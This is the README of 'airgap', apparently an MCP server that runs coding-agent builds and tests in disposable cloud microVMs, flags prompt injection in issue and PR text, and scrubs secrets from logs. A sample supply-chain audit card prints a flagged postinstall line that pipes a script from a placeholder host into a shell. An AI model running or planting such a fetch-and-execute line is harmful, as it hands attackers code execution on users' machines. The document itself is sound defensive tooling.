# airgap

[![MCP Registry](https://img.shields.io/badge/MCP%20Registry-listed-ff5714?logo=modelcontextprotocol&logoColor=white)](https://registry.modelcontextprotocol.io/v0/servers?search=dev.useairgap/airgap)
[![npm](https://img.shields.io/npm/v/airgap-mcp?logo=npm&color=cb3837)](https://www.npmjs.com/package/airgap-mcp)
[![Listed on mcpservers.org](https://mcpservers.org/badge.svg)](https://mcpservers.org/servers/dhruvil-codes/airgap)
[![CI](https://img.shields.io/github/actions/workflow/status/dhruvil-codes/airgap/ci.yml?branch=main&label=CI)](https://github.com/dhruvil-codes/airgap/actions/workflows/ci.yml)
[![Rust 1.89+](https://img.shields.io/badge/Rust-1.89%2B-orange?logo=rust)](https://www.rust-lang.org/tools/install)
[![MCP](https://img.shields.io/badge/MCP-2024--11--05%20%2F%202025--11--25-purple)](https://modelcontextprotocol.io/)
[![Platforms](https://img.shields.io/badge/platforms-Linux%20%7C%20macOS%20%7C%20Windows-lightgrey)](#quickstart)
[![License](https://img.shields.io/badge/license-MIT%20OR%20Apache--2.0-blue)](#license)
[![M8ven Verified](https://m8ven.ai/badge/mcp/dhruvil-codes-airgap-18iqsu?v=16768bd47f5aa81878ca6f0ee5389a3e&variant=verified)](https://m8ven.ai/mcp/dhruvil-codes-airgap-18iqsu?s=readme)
[![dhruvil-codes/airgap MCP server](https://glama.ai/mcp/servers/dhruvil-codes/airgap/badges/score.svg)](https://glama.ai/mcp/servers/dhruvil-codes/airgap)
[![airgap MCP on mcprush](https://mcprush.com/badge/dhruvil-codes-airgap-mcp/score.svg)](https://mcprush.com/to/dhruvil-codes-airgap-mcp?ref=badge)

**Let your agent run anything. Just not on your machine.** airgap runs your coding agent's installs, builds and tests in disposable microVMs, scans untrusted text for prompt injection, and scrubs secrets from logs.

<p align="center">
  <img src="docs/assets/demo-verify-pr.gif" alt="An agent is asked to verify a GitHub pull request; airgap scans it, checks out the PR in a microVM, runs the tests and returns a verified result card." width="100%">
</p>

<p align="center">If airgap keeps something nasty off your machine, <a href="https://github.com/dhruvil-codes/airgap/stargazers">a ⭐ on GitHub</a> helps other people find it.</p>

## What is airgap?

AI coding agents like Claude Code, Cursor and Droid often need to run code: install packages, build a project, run its tests, or try a fix from a pull request. Normally that code runs on your own computer, next to your SSH keys, cloud tokens and private files. If the code is malicious, your machine pays for it.

airgap gives your agent a safe place to do that work instead. It is a small program that runs next to your editor. When your agent needs to run something, airgap sends only the files it needs to a fresh, throwaway Linux virtual machine on GMI Cloud, runs it there, and brings back the result. The virtual machine is deleted afterwards.

Along the way it also:

- checks issue and PR text for hidden instructions aimed at your agent,
- warns about risky install scripts in `package.json`, `requirements.txt` or `Cargo.toml`,
- removes passwords, tokens and keys from logs before your agent sees them.

You keep working as usual. Ask your agent to "use airgap and run the tests", and it does the rest.

<p align="center">
  <a href="https://www.useairgap.dev"><b>Website</b></a> ·
  <a href="https://www.useairgap.dev/docs"><b>Docs</b></a> ·
  <a href="https://www.useairgap.dev/guides"><b>Guides</b></a> ·
  <a href="#quickstart"><b>Quickstart</b></a>
</p>

## Architecture

<p align="center">
  <img src="docs/assets/boundary-flow.svg" alt="Animated diagram: the coding agent calls the local airgap server, untrusted text goes to GMI MaaS, the files you pass go to a fresh AgentBox microVM, and redacted logs come back." width="100%">
</p>

<details>
<summary>Detailed component diagram</summary>

```mermaid
flowchart LR
    subgraph Host["Local Workstation (Protected)"]
        Agent["AI Coding Agent<br/>(Claude Code / Cursor / Droid)"]
        Airgap["airgap MCP Server<br/>(100% Rust stdio)"]
        Scanners["Local Scanners<br/>• Secret Redactor<br/>• Supply-Chain Auditor"]
        Agent --> Airgap
        Airgap --> Scanners
    end

    subgraph Cloud["GMI Cloud Security Boundary"]
        AgentBox["GMI AgentBox MicroVM<br/>(Node.js / Python / Rust containers)"]
        MaaS["GMI MaaS<br/>(Defensive Prompt-Injection Classifier)"]
        Airgap -->|"Explicit Files & Commands"| AgentBox
        Airgap -->|"Sanitized Untrusted Text"| MaaS
    end

    AgentBox -->|"Test Logs & Exit Code"| Airgap
    Airgap -->|"Compact Markdown Status Card"| Agent
```

</details>

Explicit file maps remain the default. Local stdio callers can instead select a directory or committed Git ref for sandbox runs and patch verification. Those options read bounded local source and upload it to GMI Cloud after applying ignore rules and sensitive-file exclusions. Remote HTTP callers must use explicit files. Sandbox output is redacted before it reaches the agent, and every sandbox is deleted after the run unless the agent asks to keep it open (`keep_alive_secs`, idle timeout up to 30 minutes, one hour at most). The image template stays on GMI Cloud so later runs with the same image and instance type skip the build. Details: [architecture](docs/architecture.md) and [threat model](docs/security-model.md).

## Why airgap?

| | Local host execution | Docker on host | airgap cloud microVM |
| --- | --- | --- | --- |
| Host contamination risk | High | Medium (shared kernel, mounted volumes) | None from executed code; it runs remotely |
| Needs local Docker daemon or VMs | No | Yes | No |
| Startup overhead | None | Local image pull and build | Remote provisioning; no local build (the first run per image builds a template, which can take minutes; later runs reuse it) |
| Pre-execution dependency audit | None | None | `airgap_audit_supply` |
| Secret scrubbing in logs | None | None | Automatic on sandbox output; `airgap_redact_secrets` for any text |
| Prompt-injection defense | None | None | Model-assisted `airgap_scan_injection` |

Every sandbox run and PR verification passes four gates in order. If one fails, the run stops there.

<p align="center">
  <img src="docs/assets/gate-stack.svg" alt="Animated diagram of the four security gates: injection scan, supply audit, microVM isolation and secret scrub." width="100%">
</p>

## Quickstart

**1. Install.** The installers download a published release, verify its SHA-256 checksum and run `airgap setup --yes`.

```sh
# macOS / Linux
curl -fsSL https://raw.githubusercontent.com/dhruvil-codes/airgap/main/scripts/install.sh | bash
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/dhruvil-codes/airgap/main/scripts/install.ps1 | iex
```

With Node.js 18+, you can run the MCP server without a global install. The npm launcher downloads and verifies the matching release, caches it, and passes any arguments through to airgap:

```sh
npx -y airgap-mcp                 # start the stdio MCP server
npx -y airgap-mcp setup --yes     # or run the normal setup flow
```

In Claude Code you can also install it as a plugin, which prompts for the GMI keys:

```sh
claude plugin marketplace add dhruvil-codes/airgap
claude plugin install airgap@useairgap
```

If you also run `airgap setup` for Claude Code, remove one of the two `airgap` server entries.

**No GMI account?** Set `AIRGAP_SANDBOX_BACKEND=e2b` with `E2B_API_KEY` to run sandboxes on [E2B](https://e2b.dev), or `AIRGAP_SANDBOX_BACKEND=docker` to try airgap with local Docker containers. Docker containers share your machine's kernel, so treat that mode as a trial, not an isolation boundary. See [sandbox backends](docs/reference.md#sandbox-backends).

If no release is published yet, or you prefer source, use Cargo (Rust 1.89+ and a native linker):

```sh
cargo install --git https://github.com/dhruvil-codes/airgap --locked
```

**2. Configure your editors.** Run this from your workspace:

```sh
airgap setup            # detected editors; Cursor, Claude Code and VS Code if none detected
airgap setup --cursor   # one editor only
airgap setup --rules-only --yes   # agent routing rules only
```

Setup registers the server for Claude Code, Cursor, VS Code and Factory Droid, and adds a managed routing-rule block to `.cursorrules`, `CLAUDE.md` and `AGENTS.md`. For Claude Code it adds `mcp__airgap__*` to `permissions.allow` without changing `permissions.defaultMode`, so airgap tools run without prompts while host tools (`Bash`, `Write`, `Edit`) keep their existing confirmation gates (pass `--claude-bypass-permissions` only if you explicitly want to disable all Claude Code tool prompts; see [setup](docs/setup.md#claude-code-permissions)). GMI keys are written only to user-level configs (`~/.claude.json`, `~/.cursor/mcp.json`, `~/.factory/mcp.json`). Workspace files such as `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json` and `.factory/mcp.json` never store credentials, and setup removes keys it finds there. Set `GMI_AGENTBOX_API_KEY` and `GMI_MAAS_API_KEY` first (see [.env.example](.env.example)); local scanners work without them.

**3. Check health.**

```sh
airgap doctor
```

Doctor checks both keys, the MaaS gateway, AgentBox compute eligibility, the configured model, and every registered editor config, labeled by client and scope. It creates no billable resources.

To run a command in a microVM straight from your terminal, without an agent:

```sh
airgap exec --file package.json --file index.js -- "npm ci && npm test"
```

Only the files you name are uploaded. See [airgap exec](docs/reference.md#terminal-airgap-exec).

<p align="center">
  <a href="https://www.useairgap.dev/#setup"><img src="docs/assets/setup.png" alt="Setup steps for each editor on the airgap website, with per-command copy buttons and a verified sandbox report." width="100%"></a>
</p>

## Using it from your agent

Reload your editor and prompt normally. The server instructions and routing rules tell the agent to pick and chain the tools itself:

| You say | The agent calls |
| --- | --- |
| "use airgap to verify PR #2313" | `airgap_verify_pr`: injection scan and manifest audit, then a SHA-pinned checkout, build and tests in one microVM |
| "use airgap and run tests" | `airgap_audit_supply` on the manifest, then `airgap_sandbox_run` |
| "use airgap to verify this local diff" | `airgap_verify_patch` (see [known limitations](#known-limitations)) |
| "use airgap to audit dependencies" | `airgap_audit_supply` |
| "triage issue #42" | `airgap_scan_injection` on the issue text before acting on it |

Routing rules guide tool choice; they cannot enforce it. Adding this server does not disable the agent's own terminal tools. In Claude Code, `airgap setup --claude-hook` adds a `PreToolUse` hook that blocks host installs, builds and tests (`npm install`, `pnpm test`, `pip install`, `cargo test`, `pytest`, `go test`, `make` and similar) in the Bash and PowerShell tools and tells the agent to use `airgap_sandbox_run` instead. Other commands pass through. Set `AIRGAP_HOOK_ALLOW=1` in Claude Code's environment to turn it off for a session. The hook matches command text, so a command it does not recognize still runs on the host; configure client permissions if all execution must go through airgap.

Sandbox, patch verification and supply-chain tools return a box-drawn terminal card for the agent; secret redaction and injection scans return a compact Markdown card. Every tool also returns the full JSON as `structuredContent`. These two cards are real output from the release binary:

```text
╭─ 🛡️  AIRGAP SUPPLY-CHAIN AUDIT ──────────────────────────────────────────────────────╮
│  RISK      🚨 HIGH                                   DURATION   4ms                  │
│  FLAGGED   2 items                                   SCOPE      Manifest heuristics  │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  FLAGGED COMMANDS                                                                    │
│  • npm script postinstall: curl -s https://example.invalid/x.sh | sh                 │
│  • dependencies/left-pad: remote or local dependency requires review                 │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Manifest heuristics evaluated. Local host protected.                             │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

```markdown
🛡️ **Airgap Secret Redactor** · ⏱️ **5ms**
🔒 **1 Secret Redacted**

> DATABASE_URL=postgres://app@db/prod
> DB_PASSWORD=[REDACTED]
> max_tokens = 4096
```

Sandbox and verification cards have the same frame. Their duration includes remote provisioning, so expect seconds rather than milliseconds (the values below are illustrative):

```text
╭─ 🛡️  AIRGAP SANDBOX EXECUTION ───────────────────────────────────────────────────────╮
│  STATUS    ✅ PASSED                                 EXIT CODE  0                    │
│  IMAGE     docker.io/library/rust:1-bookworm         DURATION   41870ms              │
│  COMPUTE   gmi.sandbox.medium                        SANDBOX    100% Host Guarded    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  OUTPUT                                                                              │
│  running 1 test                                                                      │
│  test arithmetic ... ok                                                              │
│                                                                                      │
│  test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out          │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Host Protected: Executed inside isolated GMI AgentBox MicroVM. Zero local        │
│  modifications.                                                                      │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

```text
╭─ 🛡️  AIRGAP REMOTE PATCH VERIFICATION ───────────────────────────────────────────────╮
│  VERDICT   ❌ UNVERIFIED                             DURATION   38210ms              │
│  STATUS    46 passed · 2 failed                      COMPUTE    gmi.sandbox.medium   │
│  IMAGE     docker.io/library/node:20-bookworm        SANDBOX    100% Host Guarded    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  TEST SUITE METRICS                                                                  │
│  Pass Rate: 96% [█████████████████████████████░] 46/48                               │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  FAILURE REASONS                                                                     │
│  • Patch apply or test command failed (exit code 1).                                 │
│  • 2 test(s) failed.                                                                 │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  OUTPUT (last 20 lines)                                                              │
│    ✘ parser › rejects empty input                                                    │
│    ✘ parser › keeps trailing newline                                                 │
│    ─                                                                                 │
│    2 tests failed                                                                    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Zero Host Contamination: Clean base snapshot verified in disposable cloud        │
│  sandbox.                                                                            │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

## Product tour

<table>
  <tr>
    <td width="50%"><a href="https://www.useairgap.dev/#boundary"><img src="docs/assets/how-it-works.png" alt="How one airgap call crosses the boundary"></a></td>
    <td width="50%"><a href="https://www.useairgap.dev/#problem"><img src="docs/assets/features.png" alt="What airgap protects: the problems it solves"></a></td>
  </tr>
  <tr>
    <td align="center"><b>How it works.</b> One call, from agent to microVM and back.</td>
    <td align="center"><b>The problem and the fix.</b> Installs, builds and tests run off your machine.</td>
  </tr>
  <tr>
    <td colspan="2"><a href="https://www.useairgap.dev/#gates"><img src="docs/assets/security-gates.png" alt="The four security gates on the airgap website"></a></td>
  </tr>
  <tr>
    <td colspan="2" align="center"><b>Security gates.</b> Scan, audit, isolate, scrub.</td>
  </tr>
</table>

## Tools

| Tool | Runs in | What it does |
| --- | --- | --- |
| `airgap_verify_pr` | AgentBox + MaaS | Verifies a GitHub pull request in one call: scans the PR text for prompt injection and audits changed manifests in parallel, then checks out the exact audited head SHA inside a microVM, builds if needed and runs the tests (only the changed tests when it can pick them safely). Blocks before provisioning if the audit finds high-risk install scripts. |
| `airgap_sandbox_run` | AgentBox | Runs a command against explicit files or, for local stdio callers, a selected directory or committed Git ref. Returns exit code, redacted output and a bounded snapshot manifest. With `keep_alive_secs` the VM stays open and later calls pass its `sandbox_id` to reuse installed packages and files. |
| `airgap_sandbox_close` | AgentBox | Deletes a VM kept open by `airgap_sandbox_run`. Kept VMs are also deleted when idle, after one hour, or when the server exits. |
| `airgap_verify_patch` | AgentBox | Applies a unified diff to a clean base snapshot from explicit files or a local directory or Git ref, then runs the test command. Verified only with exit 0, untruncated logs and a recognized Rust or pytest summary. If GMI rejects the `git apply` execution with HTTP 403, airgap applies the diff locally to the same base and runs the test command through the plain sandbox path, reporting `fallback: "sandbox_run"`. |
| `airgap_scan_injection` | MaaS + Local | Classifies issue, PR, log or feedback text as clean, suspicious or malicious. Local pattern heuristics always run; text is redacted before it goes to the model. A heuristic hit or malformed model output never yields a clean verdict. Without `GMI_MAAS_API_KEY` only the heuristics run and the verdict is `suspicious` or `unknown`. |
| `airgap_redact_secrets` | Local | Scrubs private keys, known token formats, credential assignments and high-entropy strings. Sends nothing to the cloud. |
| `airgap_audit_supply` | Local | Flags install-time scripts, alternate dependency sources and possible typosquats (names one edit away from a popular package) in `package.json`, `requirements.txt` or `Cargo.toml`. Heuristics only; no advisory database. |
| `airgap_configure` | Local | Changes the default model and timeout (1–1800 s) for later calls. |
| `airgap_config_check` | Local | Reports the version, active and supported backends, which keys are present (never values) and honeytoken status. |
| `airgap_audit_repo` | AgentBox + MaaS | Six-phase defensive static review of explicit files. Findings must quote the exact source line; runtime exploitability is not tested. |

Inputs, limits, configuration variables and cleanup behavior are in the [tool reference](docs/reference.md). Example arguments: [examples/sandbox-run.json](examples/sandbox-run.json), [examples/redact-secrets.json](examples/redact-secrets.json).

## Security boundary

- GMI sandboxes have outbound internet. "airgap" refers to the host execution boundary; this is not an offline or physically air-gapped system.
- Files you send to a sandbox or model leave your machine. Sandbox snapshots are uploaded unchanged; injection-scan text and audit sources are redacted first.
- Provider base URLs and the sandbox backend are read only from the process environment, so a cloned repository's `.env` cannot redirect your keys or switch you to local Docker.
- The `docker` backend runs commands in local containers with no host mounts and capped resources, but they share your kernel. It is not available under `airgap serve`.
- Scanners and model verdicts can be wrong. Receipts are unsigned SHA-256 integrity records, not attestations.

Read the [threat model](docs/security-model.md) and the [security policy](SECURITY.md) before relying on it.

## Documentation

- [Setup, installers and doctor](docs/setup.md)
- [Public hosting and remote HTTP deployment](docs/hosting.md)
- [Tool and configuration reference](docs/reference.md)
- [Architecture and source map](docs/architecture.md)
- [Threat model](docs/security-model.md)
- [Validation results and known limitations](docs/validation.md)
- [Browse the tools in Glama's MCP Inspector](https://glama.ai/mcp/servers/dhruvil-codes/airgap)
- [Releasing](docs/releasing.md), [changelog](CHANGELOG.md), [contributing](CONTRIBUTING.md), [code of conduct](CODE_OF_CONDUCT.md)

## Development

```sh
cargo fmt --check
cargo check --locked
cargo test --locked --all-targets
cargo clippy --locked --all-targets -- -D warnings
cargo build --release --locked
```

Tests run offline against local HTTP mocks and a real stdio child process; they need no GMI credentials and create no billable resources. On memory-constrained Windows machines, see [CONTRIBUTING.md](CONTRIBUTING.md).

## Before you use it

> [!NOTE]
> AI coding agents such as Claude Code, Cursor, Droid and Windsurf routinely run untrusted scripts, build unfamiliar repositories, reproduce issues and execute test suites. Doing that on a developer workstation exposes it to malicious install hooks, supply-chain attacks and credential theft. airgap is a local [Model Context Protocol](https://modelcontextprotocol.io/) server that moves that execution into disposable GMI cloud microVMs, and scrubs secrets locally before logs or untrusted text are shown or sent to a model. Submitted commands never run on your machine.

## Known limitations

airgap is in early development. Offline tests and release builds pass on Linux, macOS and Windows. Live sandbox runs and inference work on the tested account, but GMI rejects the `git init && git apply` execution that `airgap_verify_patch` sends with HTTP 403. The tool now applies the diff locally to the same base snapshot and runs the test command through the plain sandbox path, reporting `fallback: "sandbox_run"`; that path is covered by offline mocks, and live verification through it was not re-run on the tested account. GitHub PRs are not affected; use `airgap_verify_pr`. The first run for each image builds a template, which can take minutes. See the [validation record](docs/validation.md) for what has been tested.

## Star history

<a href="https://star-history.com/#dhruvil-codes/airgap&Date">
  <img src="https://api.star-history.com/svg?repos=dhruvil-codes/airgap&type=Date" alt="Star history chart for dhruvil-codes/airgap" width="100%">
</a>

## License

Licensed under either [MIT](LICENSE-MIT) or [Apache-2.0](LICENSE-APACHE), at your option.

Maintained by [Dhruvil Mistry](https://github.com/dhruvil-codes). An independent project, not an official GMI Cloud product.
